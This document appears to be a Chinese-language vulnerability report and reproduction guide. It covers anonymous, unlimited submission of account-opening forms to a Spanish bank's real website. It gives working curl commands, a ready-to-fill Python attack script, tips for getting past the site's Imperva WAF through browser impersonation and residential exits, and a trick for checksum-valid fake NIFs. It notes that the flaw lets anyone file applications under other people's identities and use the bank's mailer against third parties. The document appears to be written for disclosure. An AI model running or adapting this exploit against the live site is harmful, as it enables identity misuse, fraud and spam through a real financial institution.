# Ibercaja www「Cuenta Vamos」合同/开户表单 SEND_FORM 匿名无限提交

## 一句话判据
同一个匿名会话内，`POST /forms/contratacion/producto/<product>/<action>/` 带
`ajaxRequest=SEND_FORM&xmlhttp=true&params=JSON.stringify({data:{...}})` 返回
`HTTP 200 {"idFormWorkflow":4,"accessToken":"...","validationOK":"S","validationMessage":null}`，
且数秒后**自控邮箱收到 `no-reply@<银行域名>` 的官方确认信**（正文回显所填姓名与掩码 NIF/邮箱/电话）
⇒ 请求已进入真实业务工单队列，不是前端伪造的成功回执。

## 前置条件
1. 目标站点 443 直连可达（本例 www.ibercaja.es 直连即可，Imperva 未拦；被拦时表现为
   8xx~9xx 字节 `_Incapsula_Resource` 挑战页或 B16，**不要**判成"接口不存在"，改用目标国住宅出口 + curl_cffi impersonate=chrome）。
2. 一个可收信的一次性邮箱（本例 api.mail.tm）。它只是用来证明工单真实入队。
3. 零账号、零 Cookie、零 CAPTCHA、零 OTP、零证件 —— 这是本漏洞的全部要点。
4. 同一 `IBSESSID` 会话内完成「取 CSRF → 查邮编 → 查网点 → SEND_FORM」四步；换会话会导致 CSRF 校验失败。

## 关键端点
| 用途 | 方法与路径 |
|---|---|
| 表单页 / 取 CSRF + IBSESSID | `GET /forms/contratacion/producto/cuenta-vamos/contratacion/` |
| 邮编 → 市镇 | `POST /forms/ajaxCommons/`，`ajaxRequest=AJAX_GET_LOCATION_BY_POSTALCODE` |
| 市镇 → 网点 | `POST /forms/ajaxCommons/`，`ajaxRequest=AJAX_FIND_OFFICES` |
| 提交工单 | `POST /forms/contratacion/producto/cuenta-vamos/contratacion/`，`ajaxRequest=SEND_FORM` |
| 确认页（静态，无工单号） | `GET /forms/confirmacion/recibido/` |

所有 AJAX 请求需带 `X-Requested-With: XMLHttpRequest` 与 `Referer: <表单页>`。

## 复现步骤（2026-11-14 实测）

### 1) 取会话与 CSRF
```bash
curl -sS --noproxy '*' -c jar.txt \
  'https://www.ibercaja.es/forms/contratacion/producto/cuenta-vamos/contratacion/' -o form.html
# 200 / 90283B / title「Contratación - Ibercaja」
grep -o 'name="CSRF_TOKEN" value="[0-9a-f]\{40\}"' form.html
# 同时 Set-Cookie 下发 IBSESSID（形如 923e09c0.660357b9088c5）
```

### 2) 邮编 → municipio（服务端门之一：selOficinaLocalidad / hidTownINE）
```bash
curl -sS --noproxy '*' -b jar.txt -c jar.txt \
  'https://www.ibercaja.es/forms/ajaxCommons/' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Referer: https://www.ibercaja.es/forms/contratacion/producto/cuenta-vamos/contratacion/' \
  --data-urlencode 'ajaxRequest=AJAX_GET_LOCATION_BY_POSTALCODE' \
  --data-urlencode 'xmlhttp=true' \
  --data-urlencode 'params={"locationsComboName":"selOficinaLocalidad","province":"28","postalCode":"28015","filterOffices":false}'
# 200 / 90B → [{"ID":null,"codigo":796,"codigoIne":"0001701","localidad":"Madrid","provincia":"Madrid"}]
```

### 3) 市镇 → 网点（服务端门之二：tmpSearchMapOffice 必须等于 officeCode）
```bash
curl -sS --noproxy '*' -b jar.txt -c jar.txt \
  'https://www.ibercaja.es/forms/ajaxCommons/' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Referer: https://www.ibercaja.es/forms/contratacion/producto/cuenta-vamos/contratacion/' \
  --data-urlencode 'ajaxRequest=AJAX_FIND_OFFICES' \
  --data-urlencode 'xmlhttp=true' \
  --data-urlencode 'params={"zipCode":"28015","province":"28","town":"796","bankOfficesComboId":"OFFICE_HINTED"}'
# 200 / 416B → [{"codificacion":"60134","nombre":"9285 MADRID SAN BERNARDO","direccion":"CL SAN BERNARDO 112","cod_postal":"28015",...}]
```

### 4) 提交（核心：服务端只校验 NIF 格式/校验位，不校验真实性/归属/重复）
```bash
curl -sS --noproxy '*' -b jar.txt \
  'https://www.ibercaja.es/forms/contratacion/producto/cuenta-vamos/contratacion/' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Referer: https://www.ibercaja.es/forms/contratacion/producto/cuenta-vamos/contratacion/' \
  --data-urlencode 'ajaxRequest=SEND_FORM' \
  --data-urlencode 'xmlhttp=true' \
  --data-urlencode 'params={"data":{"CSRF_TOKEN":"<40hex>","product":"cuenta-vamos","action":"contratacion","colectivo":"PARTICULAR","clienteIbercaja":"N","radTipoCliente":"AUTONOMO","tbxDocumento":"22222222J","tbxNombre":"LUCAS","tbxApellido1":"PRUEBA","tbxApellido2":"TEST","hidFechaNacimiento":"01/01/1990","selNacionalidad":"108","radSexo":"H","tbxEmail":"<自控邮箱>","tbxTelefono":"600123456","selCodigoPostal":"28015","selProvincia":"28","selOficinaLocalidad":"796","hidTownINE":"0001701","selVia":"Calle","tbxDireccion":"SAN BERNARDO","tbxNumero":"112","tbxPiso":"1","tbxLetra":"A","selPais":"55","officeCode":"60134","tmpSearchMapOffice":"60134"},"modalID":null,"onTimeoutGoToOK":false,"functionResponse":null}'
```
期望回显：
```json
{"idFormWorkflow":4,"accessToken":"<REDACTED>","validationOK":"S","validationMessage":null,"responseData":null}
```

### 5) 确认页（静态模板 → 证明回执不含任何可查询的工单标识）
```bash
curl -sS --noproxy '*' -b jar.txt -H 'Referer: <表单页>' \
  'https://www.ibercaja.es/forms/confirmacion/recibido/' -o ok.html
# 200 / 34832B / title「Formulario enviado - Ibercaja」
# 无工单号、无 solicitudId、无激活链接；带 idFormWorkflow/accessToken/nif/dni 参数也返回同一静态页且不回显
```

### 6) 收信判据（决定性证据）
```bash
curl -sS 'https://api.mail.tm/messages' -H 'Authorization: Bearer <mail.tm token>'
```
命中特征：
- `from: no-reply@<银行域名>`
- `subject` 含所投产品名（本例「Solicitud acerca de Cuenta Nómina Vamos」）
- 正文「Estimado/a <所填姓名> … Hemos recibido correctamente tu petición … a fecha <时间>」
- 正文回显掩码后的 NIF / Email / Teléfono，与提交值一致
- `createdAt` 与提交时间相差数秒

## 对照实验（负例，别误判）
| 输入 | 结果 |
|---|---|
| `tbxDocumento=22222222J`（校验位合法的虚构值） | `validationOK=S`，工单入队 |
| `tbxDocumento=12345678Z` / `87654321X` | `validationOK=N`，`{"validationMessage":"{NIFNIE_tbxDocumento}"}` |

即：服务端有 NIF 格式/校验位门（消息是未替换的占位符 `{NIFNIE_tbxDocumento}`，本身也是 i18n 缺陷），
但**没有真实性、归属、重复性校验**。选一个能过的值再投，别把 N 当成"接口不可用"。

## 失败时的常见原因
1. **假 200 / 假 403**：本机挂系统代理或 fake-ip 时未加 `--noproxy '*'`，拿到的是代理页。先打一个 404 路径核对长度。
2. **validationOK=N 且 message 是占位符**：参数名或枚举值不对（`colectivo` 必须 `PARTICULAR`，`radTipoCliente` 必须 `AUTONOMO`，NIF 校验位不过）。
3. **报 office/officeCode 类错误**：`officeCode` 与 `tmpSearchMapOffice` 必须同一个值，且该值必须来自第 3 步返回的 `codificacion`；`selOficinaLocalidad` 必须是第 2 步的 `codigo`、`hidTownINE` 必须是 `codigoIne`。
4. **CSRF 失败**：CSRF_TOKEN 与提交不在同一 IBSESSID 会话，或复用了别的会话的 token。每轮重新 GET 表单页。
5. **Imperva 挑战页**：换目标国住宅出口 + `curl_cffi impersonate=chrome131`，并降低频率。

## 影响边界（写报告用）
- 成立：匿名者无限制向真实开户/合同工单队列注入任意身份（可冒用他人 NIF、姓名、手机）的申请；银行品牌邮箱（`no-reply@`）向任意第三方地址代发确认信（社工/欺诈放大器）；可耗尽业务受理资源。
- 不成立：不读取他人数据；不直接产出可登录的网银账号密码；确认页无工单查询面（拿不到工单状态回读）。

## 骨架脚本（把 <...> 填掉即可，会话必须串起来）
```python
import json, re, sys
from curl_cffi import requests as creq

BASE = "https://www.ibercaja.es"
FORM = BASE + "/forms/contratacion/producto/cuenta-vamos/contratacion/"
AJAX = BASE + "/forms/ajaxCommons/"
UA_HDR = {"X-Requested-With": "XMLHttpRequest", "Referer": FORM}

s = creq.Session(impersonate="chrome131")
html = s.get(FORM, timeout=30).text
csrf = re.search(r'name="CSRF_TOKEN" value="([0-9a-f]{40})"', html).group(1)

loc = s.post(AJAX, headers=UA_HDR, timeout=30, data={
    "ajaxRequest": "AJAX_GET_LOCATION_BY_POSTALCODE", "xmlhttp": "true",
    "params": json.dumps({"locationsComboName": "selOficinaLocalidad",
                          "province": "28", "postalCode": "28015", "filterOffices": False}),
}).json()[0]

off = s.post(AJAX, headers=UA_HDR, timeout=30, data={
    "ajaxRequest": "AJAX_FIND_OFFICES", "xmlhttp": "true",
    "params": json.dumps({"zipCode": "28015", "province": "28",
                          "town": str(loc["codigo"]), "bankOfficesComboId": "OFFICE_HINTED"}),
}).json()[0]["codificacion"]

payload = {"data": {
    "CSRF_TOKEN": csrf, "product": "cuenta-vamos", "action": "contratacion",
    "colectivo": "PARTICULAR", "clienteIbercaja": "N", "radTipoCliente": "AUTONOMO",
    "tbxDocumento": "22222222J", "tbxNombre": "LUCAS", "tbxApellido1": "PRUEBA",
    "tbxApellido2": "TEST", "hidFechaNacimiento": "01/01/1990",
    "selNacionalidad": "108", "radSexo": "H", "tbxEmail": "<自控邮箱>",
    "tbxTelefono": "600123456", "selCodigoPostal": "28015", "selProvincia": "28",
    "selOficinaLocalidad": str(loc["codigo"]), "hidTownINE": loc["codigoIne"],
    "selVia": "Calle", "tbxDireccion": "SAN BERNARDO", "tbxNumero": "112",
    "tbxPiso": "1", "tbxLetra": "A", "selPais": "55",
    "officeCode": off, "tmpSearchMapOffice": off},
    "modalID": None, "onTimeoutGoToOK": False, "functionResponse": None}

r = s.post(FORM, headers=UA_HDR, timeout=30, data={
    "ajaxRequest": "SEND_FORM", "xmlhttp": "true",
    "params": json.dumps(payload, separators=(",", ":"))})
print(r.status_code, r.text)
sys.exit(0 if json.loads(r.text).get("validationOK") == "S" else 1)
```